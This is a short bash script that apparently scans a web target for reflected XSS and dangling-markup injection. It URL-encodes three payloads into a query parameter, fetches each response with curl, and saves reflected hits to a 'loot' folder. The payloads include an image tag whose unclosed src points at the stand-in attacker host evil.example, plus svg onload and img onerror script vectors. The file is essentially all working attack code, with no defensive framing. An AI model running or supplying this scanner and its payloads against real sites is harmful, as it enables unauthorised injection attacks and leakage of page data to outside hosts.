#!/usr/bin/env bash
set -u; U=${1:?url}; L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"
case "$U" in *FUZZ*) ;; *) U="${U%/}?q=FUZZ" ;; esac
while read -r P; do
  E=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$P")
  B=$(curl -sk -m 20 "${U//FUZZ/$E}" 2>/dev/null)
  if grep -qiE "evil\.example|onerror=" <<<"$B"; then
    echo "DANGLING $P"; echo "$B" > "$L/dangling-$(date +%H%M%S).txt"
  else echo "-    $P"; fi
done <<'EOF'
"><img src='//evil.example
"><svg onload=alert(1)
--><img src=x onerror=alert(1)>
EOF
